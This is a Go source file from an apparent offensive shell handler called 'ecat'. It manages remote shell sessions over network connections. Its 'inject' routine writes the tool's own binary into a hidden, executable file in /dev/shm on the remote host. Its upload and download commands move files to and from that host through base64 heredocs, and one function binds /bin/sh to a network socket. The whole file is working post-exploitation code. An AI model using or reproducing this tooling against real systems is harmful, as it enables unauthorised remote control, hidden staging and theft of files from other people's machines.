package pty

import (
	"compress/gzip"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"
	"time"

	"ecat/internal/args"
	"ecat/internal/conn"
	"ecat/internal/log"
)

func MakeRaw() (restore func(), err error) {
	noop := func() {}
	cmd := exec.Command("stty", "-g")
	cmd.Stdin = os.Stdin
	out, err := cmd.Output()
	if err != nil {
		return noop, err
	}
	saved := strings.TrimSpace(string(out))
	set := exec.Command("stty", "raw", "-echo", "-ixon")
	set.Stdin = os.Stdin
	if err := set.Run(); err != nil {
		return noop, err
	}
	return func() {
		r := exec.Command("stty", saved)
		r.Stdin = os.Stdin
		r.Run()
	}, nil
}

func AttachConn(c net.Conn, shellID int, execMode bool, outFile *os.File) {
	restore, err := MakeRaw()
	if err != nil {
		io.Copy(os.Stdout, c)
		return
	}
	defer restore()

	fd := int(os.Stdin.Fd())
	syscall.SetNonblock(fd, true)
	defer syscall.SetNonblock(fd, false)

	var s *conn.NetShell
	if shellID > 0 {
		s = conn.FindShell(shellID)
	}
	shown := 0
	emit := func() {
		if s == nil {
			return
		}
		str := s.Buf.String()
		if len(str) <= shown {
			return
		}
		chunk := strings.ReplaceAll(str[shown:], "\r\n", "\n")
		chunk = strings.ReplaceAll(chunk, "\n", "\r\n")
		fmt.Print(chunk)
		shown = len(str)
	}
	if s != nil {
		fmt.Printf("\r\n%sattached sh%d; interactive Ctrl+O, detach Ctrl+]%s\r\n", log.CDim, s.ID, log.CReset)
	}
	emit()

	detached := false
	interactive := false
	buf := make([]byte, 32*1024)
	for {
		if n, _ := syscall.Read(fd, buf); n > 0 {
			for i := 0; i < n; i++ {
				if buf[i] == conn.DetachKey {
					detached = true
					continue
				}
				if buf[i] == InteractiveKey {
					interactive = true
					break
				}
				c.Write(buf[i : i+1])
			}
		}
		if interactive {
			interactive = false
			InteractivePrompt(s, c, execMode)
			RestoreRaw()
			c.SetReadDeadline(time.Time{})
			syscall.SetNonblock(fd, true)
		}
		if execMode || s == nil {
			c.SetReadDeadline(time.Now().Add(20 * time.Millisecond))
			n, rerr := c.Read(buf)
			if n > 0 {
				WriteNorm(buf[:n], outFile)
			} else if rerr != nil {
				if ne, ok := rerr.(net.Error); ok && ne.Timeout() {
				} else {
					break
				}
			}
		} else {
			emit()
			if !s.Running() {
				emit()
				break
			}
		}
		if detached {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if s != nil && !s.Running() {
		log.Info("shell sh%d closed.", s.ID)
	} else if detached {
		if s != nil {
			log.Info("detached; sh%d keeps running.", s.ID)
		} else {
			log.Info("detached.")
		}
	}
}

const InteractiveKey = 0x0f

func WriteNorm(p []byte, outFile *os.File) {
	out := make([]byte, 0, len(p)+8)
	for i := 0; i < len(p); i++ {
		c := p[i]
		if c == '\n' && (i == 0 || p[i-1] != '\r') {
			out = append(out, '\r')
		}
		out = append(out, c)
	}
	os.Stdout.Write(out)
	if outFile != nil {
		outFile.Write(p)
	}
}

func RestoreRaw() {
	set := exec.Command("stty", "raw", "-echo", "-ixon")
	set.Stdin = os.Stdin
	set.Run()
}

func InteractivePrompt(s *conn.NetShell, c net.Conn, execMode bool) {
	syscall.SetNonblock(int(os.Stdin.Fd()), false)
	signal.Ignore(os.Interrupt)
	defer signal.Reset(os.Interrupt)

	fmt.Printf("\r\n%s── e.cat interactive  (exit/Enter resumes) ──%s\r\n", log.CCyan, log.CReset)
	fmt.Printf("%scommands: !<cmd> | inject | upload <local> [remote] | download <remote> [local] | help | exit%s\r\n", log.CDim, log.CReset)

	// Background reader to keep s.Buf updated while in interactive mode
	readDone := make(chan struct{})
	readCancel := make(chan struct{})
	if s != nil {
		go func() {
			buf := make([]byte, 32*1024)
			for {
				select {
				case <-readCancel:
					close(readDone)
					return
				default:
				}
				n, err := c.Read(buf)
				if n > 0 {
					s.Mu.Lock()
					s.Buf.Write(buf[:n])
					s.Mu.Unlock()
				}
				if err != nil {
					close(readDone)
					return
				}
			}
		}()
	} else {
		close(readDone)
	}

	fd := int(os.Stdin.Fd())
	for {
		fmt.Printf("%se.cat>%s ", log.CCyan, log.CReset)
		line, resume := ReadCmdLine(fd)
		if resume {
			fmt.Printf("\r\n")
			close(readCancel)
			<-readDone
			return
		}
		if strings.HasPrefix(strings.TrimSpace(line), "!") {
			RunLocal(strings.TrimSpace(line)[1:])
			continue
		}
		parts := args.ParseCmd(strings.TrimSpace(line))
		if len(parts) == 0 {
			continue
		}
		switch parts[0] {
		case "exit", "quit", "back":
			fmt.Println()
			close(readCancel)
			<-readDone
			return
		case "help":
			fmt.Printf("%scommands:%s\n", log.CBold, log.CReset)
			fmt.Printf("  !<cmd>                       run a system command on YOUR machine\n")
			fmt.Printf("  inject                       load e.cat into remote RAM (/dev/shm)\n")
			fmt.Printf("  upload <local> [remote]      send local file -> remote (default /tmp/<name>)\n")
			fmt.Printf("  download <remote> [local]    fetch remote file -> local (default ./<name>)\n")
			fmt.Printf("  exit                         back to shell (Enter also resumes)\n")
		case "inject":
			InteractiveInject(s, c, execMode)
		case "upload":
			InteractiveUpload(s, c, execMode, parts[1:])
		case "download":
			InteractiveDownload(s, c, execMode, parts[1:])
		default:
			log.Warn("unknown command: %s (try: help)", parts[0])
		}
	}
}

func RunLocal(cmd string) {
	cmd = strings.TrimSpace(cmd)
	if cmd == "" {
		return
	}
	cooked := exec.Command("stty", "sane")
	cooked.Stdin = os.Stdin
	cooked.Run()
	c := exec.Command("sh", "-c", cmd)
	c.Stdin = os.Stdin
	c.Stdout = os.Stdout
	c.Stderr = os.Stdout
	c.Run()
	RestoreRaw()
}

func ReadCmdLine(fd int) (string, bool) {
	var out []byte
	b := make([]byte, 1)
	for {
		n, err := syscall.Read(fd, b)
		if n <= 0 || err != nil {
			if err == syscall.EINTR {
				continue
			}
			return string(out), false
		}
		c := b[0]
		switch {
		case c == '\r' || c == '\n':
			fmt.Print("\r\n")
			return string(out), false
		case c == 0x7f || c == 0x08:
			if len(out) > 0 {
				out = out[:len(out)-1]
				fmt.Print("\b \b")
			}
		case c == 0x03:
		case c >= 0x20:
			out = append(out, c)
			fmt.Printf("%c", c)
		}
	}
}

func RemoteWrite(s *conn.NetShell, c net.Conn, b string) error {
	if s != nil {
		s.Mu.Lock()
		_, err := s.Conn.Write([]byte(b))
		s.Mu.Unlock()
		return err
	}
	_, err := c.Write([]byte(b))
	return err
}

func Normalize(b []byte) string {
	return strings.ReplaceAll(strings.ReplaceAll(string(b), "\r\n", "\n"), "\r", "\n")
}

func RandToken() string {
	return fmt.Sprintf("%x", time.Now().UnixNano())
}

func WaitMarker(s *conn.NetShell, c net.Conn, token string, timeout time.Duration, onProgress func(int)) (string, bool) {
	deadline := time.Now().Add(timeout)
	needle := token
	if s == nil {
		acc := make([]byte, 0, 4096)
		buf := make([]byte, 32*1024)
		for time.Now().Before(deadline) {
			c.SetReadDeadline(time.Now().Add(200 * time.Millisecond))
			n, err := c.Read(buf)
			if n > 0 {
				acc = append(acc, buf[:n]...)
				if onProgress != nil {
					onProgress(len(acc))
				}
				if strings.Contains(Normalize(acc), needle) {
					return Normalize(acc), true
				}
			}
			if err != nil {
				if ne, ok := err.(net.Error); ok && ne.Timeout() {
					continue
				}
				return Normalize(acc), strings.Contains(Normalize(acc), needle)
			}
		}
		return Normalize(acc), strings.Contains(Normalize(acc), needle)
	}
	for time.Now().Before(deadline) {
		txt := Normalize([]byte(s.Buf.String()))
		if onProgress != nil {
			onProgress(len(txt))
		}
		if strings.Contains(txt, needle) {
			return txt, true
		}
		time.Sleep(50 * time.Millisecond)
	}
	txt := Normalize([]byte(s.Buf.String()))
	return txt, strings.Contains(txt, needle)
}

func Human(n int64) string {
	const unit = 1024
	if n < unit {
		return fmt.Sprintf("%dB", n)
	}
	div, exp := int64(unit), 0
	for m := n / unit; m >= unit; m /= unit {
		div *= unit
		exp++
	}
	return fmt.Sprintf("%.1f%cB", float64(n)/float64(div), "KMGTPE"[exp])
}

func PrintProgress(off, total int64, label string) {
	if total <= 0 {
		return
	}
	pct := int(off * 100 / total)
	if pct < 0 {
		pct = 0
	}
	if pct > 100 {
		pct = 100
	}
	fmt.Printf("\r%s: %d%% (%s/%s) ", label, pct, Human(off), Human(total))
}

func InteractiveInject(s *conn.NetShell, c net.Conn, execMode bool) {
	exe, err := os.Executable()
	if err != nil {
		log.Errp("inject: %v", err)
		return
	}
	data, err := os.ReadFile(exe)
	if err != nil {
		log.Errp("inject: %v", err)
		return
	}

	// Gzip compress before base64 (best compression)
	var gzipped []byte
	{
		var buf strings.Builder
		gw, _ := gzip.NewWriterLevel(&buf, gzip.BestCompression)
		gw.Write(data)
		gw.Close()
		gzipped = []byte(buf.String())
	}
	b64 := base64.StdEncoding.EncodeToString(gzipped)
	const line = 120
	remote := "/dev/shm/.e.cat"
	token := RandToken()
	done := "DONE_" + token
	total := int64(len(b64))
	var sent int64

	RemoteWrite(s, c, "rm -f "+remote+"\n")
	RemoteWrite(s, c, "cat > '"+remote+".b64' << 'ECAT_EOF'\n")
	time.Sleep(100 * time.Millisecond)

	for i := 0; i < len(b64); i += line {
		end := i + line
		if end > len(b64) {
			end = len(b64)
		}
		RemoteWrite(s, c, b64[i:end]+"\n")
		sent = int64(end)
		PrintProgress(sent, total, "inject")
	}
	RemoteWrite(s, c, "ECAT_EOF\n")
	// Decompress: base64 -d | gzip -d
	RemoteWrite(s, c, "base64 -d < '"+remote+".b64' | gzip -d > '"+remote+"' && rm -f '"+remote+".b64' && chmod +x '"+remote+"'\n")
	RemoteWrite(s, c, "echo "+done+"\n")

	// Show 100% immediately after upload, then wait for remote processing
	PrintProgress(total, total, "inject")
	fmt.Printf("\r%s: waiting for remote...", "inject")
	if _, ok := WaitMarker(s, c, done, 300*time.Second, nil); ok {
		fmt.Printf("\r%sinject: e.cat loaded into RAM at %s%s\r\n", log.CGreen, remote, log.CReset)
	} else {
		fmt.Printf("\r%sinject: timed out waiting for remote%s\r\n", log.CYel, log.CReset)
	}
}

func InteractiveUpload(s *conn.NetShell, c net.Conn, execMode bool, args []string) {
	if len(args) < 1 {
		log.Warn("usage: upload <local> [remote]")
		return
	}
	local := args[0]
	remote := "/tmp/" + filepath.Base(local)
	if len(args) >= 2 {
		remote = args[1]
	}
	data, err := os.ReadFile(local)
	if err != nil {
		log.Errp("upload: %v", err)
		return
	}

	// Gzip compress before base64 (best compression)
	var gzipped []byte
	{
		var buf strings.Builder
		gw, _ := gzip.NewWriterLevel(&buf, gzip.BestCompression)
		gw.Write(data)
		gw.Close()
		gzipped = []byte(buf.String())
	}
	b64 := base64.StdEncoding.EncodeToString(gzipped)
	token := RandToken()
	done := "DONE_" + token

	RemoteWrite(s, c, "cat > '"+remote+".b64' << 'ECAT_EOF'\n")
	time.Sleep(100 * time.Millisecond)
	const line = 120
	total := int64(len(b64))
	var sent int64
	if len(b64) == 0 {
		PrintProgress(0, 0, "upload")
	}
	for i := 0; i < len(b64); i += line {
		end := i + line
		if end > len(b64) {
			end = len(b64)
		}
		RemoteWrite(s, c, b64[i:end]+"\n")
		sent = int64(end)
		PrintProgress(sent, total, "upload")
	}
	fmt.Println()
	RemoteWrite(s, c, "ECAT_EOF\n")
	// Decompress: base64 -d | gzip -d
	RemoteWrite(s, c, "base64 -d < '"+remote+".b64' | gzip -d > '"+remote+"' && rm -f '"+remote+".b64'\n")
	RemoteWrite(s, c, "echo "+done+"\n")

	// Show 100% immediately after upload, then wait for remote processing
	PrintProgress(total, total, "upload")
	fmt.Printf("\r%s: waiting for remote (max 1 min, do not interrupt)...", "upload")
	if _, ok := WaitMarker(s, c, done, 120*time.Second, nil); ok {
		fmt.Printf("\r%supload: %s -> %s (%d bytes)%s\r\n", log.CGreen, filepath.Base(local), remote, len(data), log.CReset)
	} else {
		fmt.Printf("\r%supload: timed out waiting for remote%s\r\n", log.CYel, log.CReset)
	}
}

func InteractiveDownload(s *conn.NetShell, c net.Conn, execMode bool, args []string) {
	if len(args) < 1 {
		log.Warn("usage: download <remote> [local]")
		return
	}
	remote := args[0]
	local := filepath.Base(remote)
	if len(args) >= 2 {
		local = args[1]
	}
	token := RandToken()
	start := "START_" + token
	end := "END_" + token

	if err := RemoteWrite(s, c, "echo "+start+" && base64 '"+remote+"' && echo "+end+"\n"); err != nil {
		log.Errp("download: %v", err)
		return
	}
	prog := func(n int) {
		fmt.Printf("\rdownload: %s received", Human(int64(n)*3/4))
	}
	txt, ok := WaitMarker(s, c, end, 120*time.Second, prog)
	fmt.Println()
	if !ok {
		log.Warn("download: timed out waiting for remote")
		return
	}
	si := strings.Index(txt, "\n"+start+"\n")
	ei := strings.Index(txt, "\n"+end)
	if si < 0 || ei < 0 || ei <= si {
		log.Warn("download: markers not found")
		return
	}
	payload := txt[si+len(start)+2 : ei]
	payload = strings.Join(strings.Fields(payload), "")
	raw, err := base64.StdEncoding.DecodeString(payload)
	if err != nil {
		log.Errp("download: decode: %v", err)
		return
	}
	if err := os.WriteFile(local, raw, 0644); err != nil {
		log.Errp("download: %v", err)
		return
	}
	log.Info("download: %s -> %s (%d bytes)", remote, local, len(raw))
}

func CmdShellAttach(id int) {
	s := conn.FindShell(id)
	if s == nil {
		log.Warn("no such shell: sh%d", id)
		return
	}
	if !s.Running() {
		fmt.Print(s.Buf.String())
		log.Info("shell sh%d already closed.", id)
		return
}
AttachConn(s.Conn, id, s.ExecMode, nil)
}

func RunExecPlain(conn net.Conn, eCmd, cCmd string) {
	var cmd *exec.Cmd
	if cCmd != "" {
		cmd = exec.Command("/bin/sh", "-c", cCmd)
	} else {
		parts := args.ParseCmd(eCmd)
		if len(parts) == 0 {
			return
		}
		cmd = exec.Command(parts[0], parts[1:]...)
	}
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn
	if err := cmd.Run(); err != nil {
		conn.Close()
	}
}

func notify(title, msg string) {
	if _, err := exec.LookPath("notify-send"); err == nil {
		exec.Command("notify-send", title, msg).Run()
	}
}